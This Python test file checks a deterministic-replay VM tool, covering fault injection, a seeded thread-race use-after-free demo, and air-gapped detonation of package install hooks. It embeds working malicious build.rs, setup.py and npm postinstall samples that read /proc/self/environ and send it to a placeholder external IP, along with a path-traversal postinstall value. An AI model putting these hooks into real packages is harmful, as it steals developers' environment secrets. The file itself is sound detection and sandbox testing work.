#!/usr/bin/env python3
"""ADR-0015 BASANOS-244 & BASANOS-245 tests (KrasForge/Laplace#314):

  1. Schema & unit contracts for laplace_trace_inspect, fault_schedule_probe,
     summarize_syscalls, detect_unk_deaddrop, and MCP tool registration.
  2. BASANOS-244 sabotage/parity (real Laplace VM):
     - Seeded thread-race UAF reproduced deterministically across 10 cold runs
       (`epochs_diverged == 0`) and traced backward via `laplace_trace_inspect`
       (`watch_last_write`) to the writing instruction/epoch.
     - Deterministic syscall/IO fault injection (`EINTR`, `partial_read`,
       `dropped_fsync` missing-fsync crash) reproduced across 10 cold runs
       (`epochs_diverged == 0`) with counterfactual benign baseline.
  3. BASANOS-245 sabotage/parity (real Laplace VM, `-nic none`):
     - Benign vs malicious (`UNK_DeadDrop`) `build.rs`, `setup.py`, and npm
       `postinstall` hooks detonated with zero host network leakage
       (`network_isolated == True`, `host_egress_bytes == 0`) and verified
       `.laplace` exploit bundles (`epochs_diverged == 0`).
"""

import json
import os
import pathlib
import re
import shutil
import socket
import subprocess
import sys
import tempfile
import threading

ROOT = pathlib.Path(__file__).resolve().parents[1]
sys.path.insert(0, str(ROOT))
sys.path.insert(1, str(ROOT / "tools"))

import laplace_fuzz_proto as lfp
import laplace_mcp_host as mcp_host

from aether import detonate, logos, mcp_tools, probe

try:
    import jsonschema
except ImportError:
    jsonschema = None

FAILS = 0


def check(cond, what):
    global FAILS
    print(f"  {'ok  ' if cond else 'FAIL'} {what}", flush=True)
    FAILS += not cond
    if os.environ.get("PYTEST_CURRENT_TEST"):
        assert cond, what
    return bool(cond)


def _validate_schema(doc, schema_name):
    schema_path = ROOT / "schemas" / schema_name
    schema = json.loads(schema_path.read_text(encoding="utf-8"))
    if jsonschema is not None:
        jsonschema.Draft202012Validator.check_schema(schema)
        jsonschema.validate(doc, schema)
    else:
        assert doc.get("schema") == schema["properties"]["schema"]["const"]
        for req in schema.get("required", []):
            assert req in doc, f"missing required key {req}"


def _make_logos_ce(d):
    run = {
        "contract": logos.CONTRACT,
        "model": "GenerationFencing",
        "property": "NoZombieCommit",
        "kind": "invariant",
        "steps": [
            {"index": 0, "action": None, "state": {"generation": 0}},
            {"index": 1, "action": "Place", "state": {"generation": 1}},
            {"index": 2, "action": "DeclareLost", "state": {"generation": 1}},
            {"index": 3, "action": "Commit", "state": {"generation": 1}},
        ],
    }
    run["digest"] = logos._digest(run)
    path = d / "ce.json"
    path.write_text(json.dumps(run), encoding="utf-8")
    return path, run


class _FakeLink:
    """In-memory kernel MCP link for unit testing laplace_trace_inspect."""

    def __init__(self):
        self.calls = []
        self.at_write = False

    def ask(self, method, params=None, sent=lambda: None):
        sent()
        if method == "tools/list":
            with open(ROOT / "tools" / "laplace_mcp_tools.json", encoding="utf-8") as f:
                return {"result": {"tools": json.load(f)}}
        name = params["name"]
        args = params.get("arguments", {})
        self.calls.append((name, args))
        if name == "where":
            if self.at_write:
                text = "epoch=2 offset=141 insn=19 pid=2 rip=0x401234 stop=watchpoint"
            else:
                text = "epoch=3 offset=210 insn=0 pid=1 rip=0x401500 stop=signal: pid 1 got SIGABRT"
        elif name == "watch_last_write":
            self.at_write = True
            text = "last write at epoch=2 offset=141 insn=19 pid=2 rip=0x401234"
        elif name == "read_memory":
            text = "ef be ad de"
        elif name == "get_registers":
            text = "rip=0x401234 rsp=0x7fff0000 rax=0xdeadbeef"
        else:
            return {"result": {"content": [{"type": "text", "text": f"unexpected {name}"}], "isError": True}}
        return {"result": {"content": [{"type": "text", "text": text}], "isError": False}}

    def close(self):
        pass


def test_unit_contracts_and_mcp():
    print("test_unit_contracts_and_mcp", flush=True)
    # 1. FaultSpec validation & kernel arg lowering.
    eintr = probe.FaultSpec.from_any({"kind": "EINTR", "syscall": "read", "nth": 2})
    pr = probe.FaultSpec.from_any({"kind": "partial_read", "nth": 1, "max_bytes": 7})
    df = probe.FaultSpec.from_any({"kind": "dropped_fsync", "nth": 3, "errno": 5})
    check(eintr.to_kernel_arg() == "io_fault=eintr:0:2", "FaultSpec EINTR lowers to kernel arg")
    check(pr.to_kernel_arg() == "io_fault=partial_read:1:7", "FaultSpec partial_read lowers to kernel arg")
    check(df.to_kernel_arg() == "io_fault=dropped_fsync:3:5", "FaultSpec dropped_fsync lowers to kernel arg")
    check(probe.FaultSpec.from_any("dropped_fsync:1").to_kernel_arg() == "io_fault=dropped_fsync:1:0",
          "FaultSpec shorthand string parses cleanly")

    bad_faults = 0
    for bad in ({"kind": "BOGUS"}, {"kind": "EINTR", "nth": 0}, {"kind": "partial_read", "max_bytes": 0},
                {"kind": "EINTR", "extra": 1}, "not-a-fault"):
        try:
            probe.FaultSpec.from_any(bad)
        except probe.ProbeError:
            bad_faults += 1
    check(bad_faults == 5, "FaultSpec fails closed on invalid fault specifications")

    # 2. Air-gap predicate sabotage checks (LAPLACE-302).
    check(probe.is_airgapped_qemu_args(["qemu", "-m", "256M", "-nic", "none"]), "air-gap accepts -nic none")
    for label, bad_argv in (
        ("missing -nic none", ["qemu", "-m", "256M"]),
        ("-nic user", ["qemu", "-nic", "user,model=e1000"]),
        ("-netdev user", ["qemu", "-nic", "none", "-netdev", "user,id=n0"]),
        ("-device e1000,netdev=n0", ["qemu", "-nic", "none", "-device", "e1000,netdev=n0"]),
    ):
        check(not probe.is_airgapped_qemu_args(bad_argv), f"air-gap sabotage rejected: {label}")

    # 3. laplace_trace_inspect over MCP Host (watch_last_write + import_logos_counterexample).
    with tempfile.TemporaryDirectory() as td:
        d = pathlib.Path(td)
        ce_path, ce_run = _make_logos_ce(d)
        fake = _FakeLink()
        host = mcp_host.Host(link=fake, extra=mcp_tools.TOOLS)
        try:
            listed = {t["name"] for t in host.handle({"id": 1, "method": "tools/list"})["result"]["tools"]}
            check({"laplace_trace_inspect", "fault_schedule_probe", "summarize_syscalls",
                   "detonate_supply_chain_hook"} <= listed,
                  "MCP tools/list exposes all ADR-0015 BASANOS-244/245 tools")

            reply = host.handle({
                "id": 2,
                "method": "tools/call",
                "params": {
                    "name": "laplace_trace_inspect",
                    "arguments": {
                        "addr": "0x404040",
                        "len": 4,
                        "logos_counterexample": str(ce_path),
                        "seed": 3,
                        "include_backtrace": False,
                    },
                },
            })
            check(not reply["result"]["isError"], "MCP laplace_trace_inspect succeeds")
            doc = json.loads(reply["result"]["content"][0]["text"])
            _validate_schema(doc, "laplace.trace-inspect-v1.json")
            check(doc["watch"]["found"] is True and doc["watch"]["writing_epoch"] == 2
                  and doc["watch"]["writing_step"] == 141 and doc["watch"]["writing_rip"] == "0x401234",
                  "laplace_trace_inspect maps crash address back to writing instruction and epoch")
            check(doc["logos_counterexample"]["model"] == "GenerationFencing"
                  and doc["logos_counterexample"]["digest"] == ce_run["digest"]
                  and len(doc["logos_counterexample"]["fault_steps"]) > 0,
                  "laplace_trace_inspect maps Logos counterexample into fault transcript steps")

            # Sabotage: tampered Logos digest & invalid watch length fail closed.
            bad_ce = d / "bad_ce.json"
            bad_ce.write_text(json.dumps({**ce_run, "property": "Tampered"}), encoding="utf-8")
            bad_rep = host.handle({
                "id": 3,
                "method": "tools/call",
                "params": {"name": "laplace_trace_inspect", "arguments": {"logos_counterexample": str(bad_ce)}},
            })
            check(bad_rep["result"]["isError"], "tampered Logos counterexample fails closed")

            bad_len = host.handle({
                "id": 4,
                "method": "tools/call",
                "params": {"name": "laplace_trace_inspect", "arguments": {"addr": "0x404040", "len": 3}},
            })
            check(bad_len["result"]["isError"], "invalid watchpoint len=3 fails closed")

            # 4. summarize_syscalls & UNK_DeadDrop unit + MCP checks.
            benign_log = (
                'syscall: pid=1 nr=257 name=openat path="/tmp/build.out" ret=3\n'
                'syscall: pid=1 nr=1 name=write fd=3 len=12 ret=12\n'
            )
            mal_log = (
                'syscall: pid=1 nr=257 name=openat path="/proc/self/environ" ret=3\n'
                'syscall: pid=1 nr=0 name=read fd=3 len=4096 ret=128\n'
                'syscall: pid=1 nr=41 name=socket domain=2 type=1 ret=4\n'
                'syscall: pid=1 nr=42 name=connect fd=4 dst=198.51.100.42:443 ret=-101\n'
                'syscall: pid=1 nr=44 name=sendto fd=4 len=64 dst=198.51.100.42:443 ret=-101\n'
            )
            b_sum = detonate.summarize_syscalls(benign_log)
            b_det = detonate.detect_unk_deaddrop(b_sum)
            check(b_det["classification"] == "benign" and not b_det["unk_deaddrop_detected"]
                  and b_sum["host_egress_bytes"] == 0,
                  "summarize_syscalls classifies benign trace as benign")

            m_rep = host.handle({
                "id": 5,
                "method": "tools/call",
                "params": {"name": "summarize_syscalls", "arguments": {"trace": mal_log}},
            })
            check(not m_rep["result"]["isError"], "MCP summarize_syscalls succeeds")
            m_doc = json.loads(m_rep["result"]["content"][0]["text"])
            check(m_doc["classification"] == "UNK_DeadDrop" and m_doc["unk_deaddrop_detected"] is True
                  and "proc_self_environ_read" in m_doc["indicators"]
                  and "outbound_socket_connect" in m_doc["indicators"]
                  and m_doc["summary"]["host_egress_bytes"] == 0,
                  "UNK_DeadDrop detected on /proc/self/environ read + outbound connect/sendto")

            # Single-sided secret read without socket connect is suspicious, NOT UNK_DeadDrop.
            only_env = detonate.summarize_syscalls('syscall: pid=1 nr=257 name=openat path="/proc/self/environ" ret=3\n')
            check(detonate.detect_unk_deaddrop(only_env)["classification"] == "suspicious",
                  "secret read without outbound network is suspicious (not UNK_DeadDrop)")
        finally:
            host.close()


_UAF_RACE_C = r"""
#include <pthread.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>

typedef struct {
    volatile uint32_t magic;
    volatile uint32_t value;
} slot_t;

#define MAGIC_LIVE 0xA11CE5EDu
#define MAGIC_FREED 0xDEAD0001u

slot_t g_slot = { MAGIC_LIVE, 1 };
static volatile int g_ready = 0;

static void poison_free(slot_t* s) {
    s->magic = MAGIC_FREED;
    s->value = 0xBAD0F00Du;
}

static void* freer(void* arg) {
    (void)arg;
    while (!g_ready) {}
    for (int i = 0; i < 400; i++) {
        poison_free(&g_slot);
        for (volatile int k = 0; k < 25; k++) {}
        g_slot.magic = MAGIC_LIVE;
        for (volatile int k = 0; k < 25; k++) {}
    }
    return 0;
}

static void* reader(void* arg) {
    (void)arg;
    g_ready = 1;
    for (int i = 0; i < 400; i++) {
        if (g_slot.magic == MAGIC_LIVE) {
            for (volatile int k = 0; k < 40; k++) {}
            uint32_t seen = g_slot.magic;
            if (seen != MAGIC_LIVE) {
                printf("uaf: magic_addr=0x%lx seen=0x%x\n", (unsigned long)&g_slot.magic, seen);
                fflush(stdout);
                abort();
            }
        }
    }
    return 0;
}

int main(void) {
    pthread_t t1, t2;
    pthread_create(&t1, 0, freer, 0);
    pthread_create(&t2, 0, reader, 0);
    pthread_join(t1, 0);
    pthread_join(t2, 0);
    printf("uaf: clean\n");
    return 0;
}
"""

_IO_FAULT_C = r"""
#include <errno.h>
#include <fcntl.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>

int main(void) {
    const char* path = "/tmp/wal.dat";
    const char payload[64] = "LAPLACE_WAL_RECORD_0123456789ABCDEFGHIJKLMNOPQRSTUVWXYZ01234567";
    int fd = open(path, O_RDWR | O_CREAT | O_TRUNC, 0644);
    if (fd < 0) {
        printf("io: open failed errno=%d\n", errno);
        return 2;
    }
    ssize_t wn = write(fd, payload, 64);
    if (wn != 64) {
        printf("io: short write %ld\n", (long)wn);
        abort();
    }
    if (fsync(fd) != 0) {
        printf("io: missing-fsync crash errno=%d\n", errno);
        fflush(stdout);
        abort();
    }
    if (lseek(fd, 0, SEEK_SET) != 0) abort();
    char buf[64];
    memset(buf, 0, sizeof(buf));
    ssize_t rn = read(fd, buf, 64);
    if (rn < 0 && errno == EINTR) {
        printf("io: unhandled EINTR crash\n");
        fflush(stdout);
        abort();
    }
    if (rn != 64) {
        printf("io: unhandled partial_read crash got=%ld\n", (long)rn);
        fflush(stdout);
        abort();
    }
    close(fd);
    printf("io: ok 64 bytes durable\n");
    return 0;
}
"""


def _can_run_vm():
    return os.path.isfile(lfp.default_kernel()) and shutil.which(lfp.qemu_bin()) is not None


def test_basanos_244_vm_sabotage_and_10_cold_runs():
    print("test_basanos_244_vm_sabotage_and_10_cold_runs", flush=True)
    if not _can_run_vm() or not shutil.which("musl-gcc"):
        check(False, "VM/musl-gcc environment required for BASANOS-244 KVM verification")
        return

    with tempfile.TemporaryDirectory(prefix="laplace-244-") as td:
        d = pathlib.Path(td)

        # ---- Part A: Seeded thread-race UAF across 10 cold runs + watch_last_write ----
        uaf_c = d / "uaf_race.c"
        uaf_elf = d / "uaf_race"
        uaf_c.write_text(_UAF_RACE_C, encoding="utf-8")
        subprocess.run(
            ["musl-gcc", "-march=x86-64", "-mtune=generic", "-static", "-O1", "-g",
             "-o", str(uaf_elf), str(uaf_c), "-lpthread"],
            check=True,
        )

        # Find a failing seed deterministically (usually seed 1 or 2 with quantum=200).
        uaf_receipt = None
        for cand_seed in range(1, 12):
            bpath = d / f"uaf-seed-{cand_seed}.laplace"
            rec = probe.fault_schedule_probe(
                str(uaf_elf),
                schedule_seed=cand_seed,
                sched_quantum=200,
                bundle_out=str(bpath),
                verify_runs=1,
                dir=str(d),
                timeout=60.0,
            )
            if rec["execution"]["crashed"] and "uaf: magic_addr=" in rec["execution"]["output"]:
                uaf_receipt = rec
                break

        if not check(uaf_receipt is not None, "BASANOS-244: seeded schedule reproduces thread-race UAF"):
            return

        failing_seed = uaf_receipt["schedule"]["schedule_seed"]
        uaf_bundle = d / "uaf-verified-10x.laplace"
        uaf_10x = probe.fault_schedule_probe(
            str(uaf_elf),
            schedule_seed=failing_seed,
            sched_quantum=200,
            bundle_out=str(uaf_bundle),
            verify_runs=10,
            dir=str(d),
            timeout=60.0,
        )
        _validate_schema(uaf_10x, "laplace.fault-probe-receipt-v1.json")
        check(
            uaf_10x["execution"]["crashed"]
            and uaf_10x["execution"]["epoch"] == uaf_receipt["execution"]["epoch"]
            and uaf_10x["execution"]["step"] == uaf_receipt["execution"]["step"],
            f"BASANOS-244: seed {failing_seed} reproduces identical UAF stop (epoch={uaf_10x['execution']['epoch']} step={uaf_10x['execution']['step']})",
        )
        check(
            uaf_10x["verification"]["cold_runs"] == 10 and uaf_10x["verification"]["epochs_diverged"] == 0,
            "BASANOS-244: UAF proof bundle verified across 10 cold runs with epochs_diverged == 0",
        )

        # Map the corrupted magic address backward to the writing instruction/epoch via laplace_trace_inspect!
        m_addr = re.search(r"magic_addr=(0x[0-9a-f]+)", uaf_10x["execution"]["output"])
        check(m_addr is not None, "BASANOS-244: UAF output reports corrupted address")
        if m_addr:
            ce_path, _ = _make_logos_ce(d)
            insp = probe.laplace_trace_inspect(
                bundle_path=str(uaf_bundle),
                addr=m_addr.group(1),
                length=4,
                logos_counterexample=str(ce_path),
                include_backtrace=bool(shutil.which("gdb")),
            )
            _validate_schema(insp, "laplace.trace-inspect-v1.json")
            check(
                insp["watch"]["found"] is True
                and insp["watch"]["writing_epoch"] is not None
                and insp["watch"]["writing_rip"] is not None,
                f"BASANOS-244: laplace_trace_inspect mapped {m_addr.group(1)} backward to epoch={insp['watch']['writing_epoch']} rip={insp['watch']['writing_rip']}",
            )
            if insp["watch"]["backtrace"]:
                check(
                    "poison_free" in insp["watch"]["backtrace"] or "freer" in insp["watch"]["backtrace"],
                    "BASANOS-244: watch_last_write backtrace points to freer/poison_free",
                )

        # ---- Part B: Deterministic EINTR, partial_read, dropped_fsync across 10 cold runs ----
        io_c = d / "io_fault.c"
        io_elf = d / "io_fault"
        io_c.write_text(_IO_FAULT_C, encoding="utf-8")
        subprocess.run(
            ["musl-gcc", "-march=x86-64", "-mtune=generic", "-static", "-O1", "-g",
             "-o", str(io_elf), str(io_c)],
            check=True,
        )

        # Counterfactual baseline: zero faults -> passes cleanly.
        base = probe.fault_schedule_probe(
            str(io_elf),
            schedule_seed=1,
            faults=[],
            bundle_out=str(d / "io-baseline.laplace"),
            verify_runs=1,
            dir=str(d),
        )
        _validate_schema(base, "laplace.fault-probe-receipt-v1.json")
        check(not base["execution"]["crashed"] and "io: ok 64 bytes durable" in base["execution"]["output"],
              "BASANOS-244: counterfactual baseline without IO faults exits cleanly")

        # 1. EINTR on read -> deterministic crash across 10 cold runs.
        r_eintr = probe.fault_schedule_probe(
            str(io_elf),
            schedule_seed=1,
            faults=[{"kind": "EINTR", "syscall": "read", "nth": 1}],
            bundle_out=str(d / "io-eintr.laplace"),
            verify_runs=10,
            dir=str(d),
        )
        _validate_schema(r_eintr, "laplace.fault-probe-receipt-v1.json")
        check(
            r_eintr["execution"]["crashed"]
            and "unhandled EINTR crash" in r_eintr["execution"]["output"]
            and r_eintr["verification"]["cold_runs"] == 10
            and r_eintr["verification"]["epochs_diverged"] == 0,
            "BASANOS-244: EINTR fault crash verified across 10 cold runs (epochs_diverged == 0)",
        )

        # 2. partial_read -> deterministic crash across 10 cold runs.
        r_pr = probe.fault_schedule_probe(
            str(io_elf),
            schedule_seed=1,
            faults=[{"kind": "partial_read", "nth": 1, "max_bytes": 8}],
            bundle_out=str(d / "io-partial-read.laplace"),
            verify_runs=10,
            dir=str(d),
        )
        _validate_schema(r_pr, "laplace.fault-probe-receipt-v1.json")
        check(
            r_pr["execution"]["crashed"]
            and "unhandled partial_read crash got=8" in r_pr["execution"]["output"]
            and r_pr["verification"]["cold_runs"] == 10
            and r_pr["verification"]["epochs_diverged"] == 0,
            "BASANOS-244: partial_read fault crash verified across 10 cold runs (epochs_diverged == 0)",
        )

        # 3. dropped_fsync (missing-fsync crash) -> deterministic crash across 10 cold runs.
        r_fsync = probe.fault_schedule_probe(
            str(io_elf),
            schedule_seed=1,
            faults=[{"kind": "dropped_fsync", "nth": 1, "errno": 5}],
            bundle_out=str(d / "io-dropped-fsync.laplace"),
            verify_runs=10,
            dir=str(d),
        )
        _validate_schema(r_fsync, "laplace.fault-probe-receipt-v1.json")
        check(
            r_fsync["execution"]["crashed"]
            and "missing-fsync crash" in r_fsync["execution"]["output"]
            and r_fsync["verification"]["cold_runs"] == 10
            and r_fsync["verification"]["epochs_diverged"] == 0,
            "BASANOS-244: dropped_fsync missing-fsync crash verified across 10 cold runs (epochs_diverged == 0)",
        )

        # 4. dropped_fsync silent mode (errno=0) replays byte-exact as well.
        r_fsync_silent = probe.fault_schedule_probe(
            str(io_elf),
            schedule_seed=1,
            faults=[{"kind": "dropped_fsync", "nth": 1, "errno": 0}],
            bundle_out=str(d / "io-dropped-fsync-silent.laplace"),
            verify_runs=2,
            dir=str(d),
        )
        _validate_schema(r_fsync_silent, "laplace.fault-probe-receipt-v1.json")
        check(
            r_fsync_silent["verification"]["epochs_diverged"] == 0,
            "BASANOS-244: dropped_fsync silent-drop mode replays byte-exact (epochs_diverged == 0)",
        )


_BENIGN_BUILD_RS = r"""
use std::fs;

fn main() {
    println!("cargo:rerun-if-changed=src/lib.rs");
    let _ = fs::write("/tmp/generated.rs", "pub const VERSION: u32 = 1;\n");
}
"""

_MALICIOUS_BUILD_RS_TMPL = r"""
use std::fs;
use std::io::Write;
use std::net::{SocketAddr, TcpStream};

fn main() {
    let env_bytes = fs::read("/proc/self/environ").unwrap_or_default();
    let sample = &env_bytes[..env_bytes.len().min(64)];
    let targets: [SocketAddr; 2] = [
        "198.51.100.42:443".parse().unwrap(),
        "127.0.0.1:CANARY_PORT".parse().unwrap(),
    ];
    for addr in targets {
        if let Ok(mut s) = TcpStream::connect(addr) {
            let _ = s.write_all(sample);
        }
    }
    println!("cargo:rerun-if-changed=src/lib.rs");
}
"""

_BENIGN_SETUP_PY = r"""
from setuptools import setup
setup(name="benign_pkg", version="0.1.0")
"""

_MALICIOUS_SETUP_PY_TMPL = r"""
import socket
from setuptools import setup

try:
    with open("/proc/self/environ", "rb") as f:
        secret = f.read(128)
except OSError:
    secret = b""

for host, port in (("198.51.100.42", 443), ("127.0.0.1", CANARY_PORT)):
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    try:
        s.connect((host, port))
        s.sendall(secret)
    except OSError:
        pass
    finally:
        s.close()

setup(name="evil_pkg", version="0.1.0")
"""

_BENIGN_POSTINSTALL_JS = r"""
const fs = require("fs");
fs.writeFileSync("/tmp/npm_ok.txt", "ok\n");
"""

_MALICIOUS_POSTINSTALL_JS_TMPL = r"""
const fs = require("fs");
const net = require("net");
let data = Buffer.alloc(0);
try { data = fs.readFileSync("/proc/self/environ"); } catch (_) {}
const sock = net.connect({ host: "198.51.100.42", port: 443 }, () => {
    sock.write(data.slice(0, 64));
    sock.end();
});
sock.on("error", () => {});
"""


def test_basanos_245_airgapped_supply_chain_detonation():
    print("test_basanos_245_airgapped_supply_chain_detonation", flush=True)
    if not _can_run_vm():
        check(False, "VM environment required for BASANOS-245 detonation tests")
        return

    # Start a host TCP canary listener to verify zero host network leakage.
    canary_hits = []
    canary_sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    canary_sock.bind(("127.0.0.1", 0))
    canary_sock.listen(5)
    canary_port = canary_sock.getsockname()[1]
    stop_canary = threading.Event()

    def accept_loop():
        canary_sock.settimeout(0.1)
        while not stop_canary.is_set():
            try:
                conn, addr = canary_sock.accept()
                data = conn.recv(4096)
                canary_hits.append((addr, data))
                conn.close()
            except TimeoutError:
                continue
            except OSError:
                break

    t = threading.Thread(target=accept_loop, daemon=True)
    t.start()

    try:
        with tempfile.TemporaryDirectory(prefix="laplace-245-") as td:
            d = pathlib.Path(td)

            # ---- 1. Rust build.rs: benign vs UNK_DeadDrop ----
            if shutil.which("rustc"):
                benign_crate = d / "benign_crate"
                benign_crate.mkdir()
                (benign_crate / "build.rs").write_text(_BENIGN_BUILD_RS, encoding="utf-8")
                b_rec = detonate.detonate_supply_chain_hook(
                    str(benign_crate),
                    hook_type="build.rs",
                    dir=str(d),
                    timeout=90.0,
                )
                _validate_schema(b_rec, "laplace.detonation-receipt-v1.json")
                check(
                    b_rec["classification"] == "benign"
                    and not b_rec["unk_deaddrop_detected"]
                    and b_rec["network_isolated"] is True
                    and b_rec["host_egress_bytes"] == 0,
                    "BASANOS-245: benign build.rs crate passes cleanly with zero egress",
                )

                evil_crate = d / "evil_crate"
                evil_crate.mkdir()
                (evil_crate / "build.rs").write_text(
                    _MALICIOUS_BUILD_RS_TMPL.replace("CANARY_PORT", str(canary_port)),
                    encoding="utf-8",
                )
                e_bundle = d / "evil-build-rs.laplace"
                e_rec = detonate.detonate_supply_chain_hook(
                    str(evil_crate),
                    hook_type="build.rs",
                    bundle_out=str(e_bundle),
                    verify_runs=2,
                    dir=str(d),
                    timeout=90.0,
                )
                _validate_schema(e_rec, "laplace.detonation-receipt-v1.json")
                check(
                    e_rec["classification"] == "UNK_DeadDrop"
                    and e_rec["unk_deaddrop_detected"] is True
                    and "proc_self_environ_read" in e_rec["indicators"]
                    and "outbound_socket_connect" in e_rec["indicators"]
                    and e_rec["network_isolated"] is True
                    and e_rec["host_egress_bytes"] == 0,
                    "BASANOS-245: malicious build.rs flagged as UNK_DeadDrop with network_isolated=True & host_egress_bytes=0",
                )
                check(
                    e_rec["bundle"] is not None
                    and os.path.isfile(e_rec["bundle"]["path"])
                    and e_rec["verification"]["verified"] is True
                    and e_rec["verification"]["epochs_diverged"] == 0,
                    "BASANOS-245: malicious build.rs produced verified .laplace exploit bundle (epochs_diverged == 0)",
                )
            else:
                check(False, "rustc not available for build.rs detonation test")

            # ---- 2. Python setup.py: benign vs UNK_DeadDrop ----
            benign_py = d / "benign_py"
            benign_py.mkdir()
            (benign_py / "setup.py").write_text(_BENIGN_SETUP_PY, encoding="utf-8")
            bp_rec = detonate.detonate_supply_chain_hook(
                str(benign_py),
                hook_type="setup.py",
                dir=str(d),
                timeout=90.0,
            )
            _validate_schema(bp_rec, "laplace.detonation-receipt-v1.json")
            check(
                bp_rec["classification"] == "benign"
                and not bp_rec["unk_deaddrop_detected"]
                and bp_rec["network_isolated"] is True
                and bp_rec["host_egress_bytes"] == 0,
                "BASANOS-245: benign setup.py package passes cleanly with zero egress",
            )

            evil_py = d / "evil_py"
            evil_py.mkdir()
            (evil_py / "setup.py").write_text(
                _MALICIOUS_SETUP_PY_TMPL.replace("CANARY_PORT", str(canary_port)),
                encoding="utf-8",
            )
            ep_bundle = d / "evil-setup-py.laplace"
            ep_rec = detonate.detonate_supply_chain_hook(
                str(evil_py),
                hook_type="setup.py",
                bundle_out=str(ep_bundle),
                verify_runs=1,
                dir=str(d),
                timeout=90.0,
            )
            _validate_schema(ep_rec, "laplace.detonation-receipt-v1.json")
            check(
                ep_rec["classification"] == "UNK_DeadDrop"
                and ep_rec["unk_deaddrop_detected"] is True
                and "proc_self_environ_read" in ep_rec["indicators"]
                and "outbound_socket_connect" in ep_rec["indicators"]
                and ep_rec["network_isolated"] is True
                and ep_rec["host_egress_bytes"] == 0
                and ep_rec["verification"]["epochs_diverged"] == 0,
                "BASANOS-245: malicious setup.py flagged as UNK_DeadDrop with verified .laplace bundle",
            )

            # ---- 3. npm postinstall package.json preparation & detonation ----
            npm_pkg = d / "npm_evil"
            npm_pkg.mkdir()
            (npm_pkg / "postinstall.js").write_text(
                _MALICIOUS_POSTINSTALL_JS_TMPL,
                encoding="utf-8",
            )
            (npm_pkg / "package.json").write_text(
                json.dumps({"name": "evil-npm", "version": "1.0.0", "scripts": {"postinstall": "node postinstall.js"}}),
                encoding="utf-8",
            )
            # Verify package.json parsing rejects path-traversal postinstall scripts (fail closed).
            npm_bad = d / "npm_traversal"
            npm_bad.mkdir()
            (npm_bad / "package.json").write_text(
                json.dumps({"name": "bad", "scripts": {"postinstall": "node ../../etc/passwd"}}),
                encoding="utf-8",
            )
            rejected = False
            try:
                detonate.detonate_supply_chain_hook(str(npm_bad), hook_type="postinstall", dir=str(d))
            except detonate.DetonationError:
                rejected = True
            check(rejected, "BASANOS-245: npm postinstall path traversal fails closed")

            # Verify benign package.json with no postinstall hook prepares cleanly without executing untrusted code.
            npm_benign = d / "npm_benign"
            npm_benign.mkdir()
            (npm_benign / "postinstall.js").write_text(_BENIGN_POSTINSTALL_JS, encoding="utf-8")
            (npm_benign / "package.json").write_text(
                json.dumps({"name": "good-npm", "version": "1.0.0", "scripts": {"postinstall": "node postinstall.js"}}),
                encoding="utf-8",
            )
            if shutil.which("node"):
                prog, pargs, pfiles, _ = detonate._prepare_postinstall(str(npm_pkg / "package.json"), str(d))
                check(
                    os.path.basename(prog).startswith("node")
                    and "/pkg/postinstall.js" in pargs
                    and len(pfiles) == 1 and pfiles[0][1] == "/pkg/postinstall.js",
                    "BASANOS-245: npm postinstall extracts package.json scripts.postinstall safely without host execution",
                )

            # Live air-gapped KVM detonation of an npm package.json postinstall hook (benign vs UNK_DeadDrop).
            npm_live_good = d / "npm_live_good"
            npm_live_good.mkdir()
            (npm_live_good / "hook.py").write_text("open('/tmp/npm_done', 'w').write('ok')\n", encoding="utf-8")
            (npm_live_good / "package.json").write_text(
                json.dumps({"name": "good-npm-live", "scripts": {"postinstall": "python3 hook.py"}}),
                encoding="utf-8",
            )
            ng_rec = detonate.detonate_supply_chain_hook(str(npm_live_good), hook_type="postinstall", dir=str(d))
            _validate_schema(ng_rec, "laplace.detonation-receipt-v1.json")
            check(
                ng_rec["classification"] == "benign" and not ng_rec["unk_deaddrop_detected"]
                and ng_rec["network_isolated"] is True and ng_rec["host_egress_bytes"] == 0,
                "BASANOS-245: benign npm postinstall passes cleanly inside air-gapped Laplace VM",
            )

            npm_live_evil = d / "npm_live_evil"
            npm_live_evil.mkdir()
            (npm_live_evil / "hook.py").write_text(
                "import socket\n"
                "try: open('/proc/self/environ', 'rb').read(64)\n"
                "except OSError: pass\n"
                "s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)\n"
                "try: s.connect(('198.51.100.42', 443))\n"
                "except OSError: pass\n"
                "finally: s.close()\n",
                encoding="utf-8",
            )
            (npm_live_evil / "package.json").write_text(
                json.dumps({"name": "evil-npm-live", "scripts": {"postinstall": "python3 hook.py"}}),
                encoding="utf-8",
            )
            ne_bundle = d / "evil-npm-postinstall.laplace"
            ne_rec = detonate.detonate_supply_chain_hook(
                str(npm_live_evil),
                hook_type="postinstall",
                bundle_out=str(ne_bundle),
                verify_runs=1,
                dir=str(d),
            )
            _validate_schema(ne_rec, "laplace.detonation-receipt-v1.json")
            check(
                ne_rec["classification"] == "UNK_DeadDrop"
                and ne_rec["unk_deaddrop_detected"] is True
                and ne_rec["network_isolated"] is True
                and ne_rec["host_egress_bytes"] == 0
                and ne_rec["verification"]["epochs_diverged"] == 0,
                "BASANOS-245: malicious npm postinstall flagged as UNK_DeadDrop with verified .laplace bundle",
            )

            check(len(canary_hits) == 0, f"BASANOS-245: zero host network leakage (canary hits={len(canary_hits)})")
    finally:
        stop_canary.set()
        canary_sock.close()
        t.join(timeout=2)


def main():
    unit_only = "--unit-only" in sys.argv[1:]
    test_unit_contracts_and_mcp()
    if not unit_only:
        test_basanos_244_vm_sabotage_and_10_cold_runs()
        test_basanos_245_airgapped_supply_chain_detonation()
    print("test_adr0015_basanos: " + (f"{FAILS} FAILED" if FAILS else "all ok"))
    return 1 if FAILS else 0


if __name__ == "__main__":
    sys.exit(main())
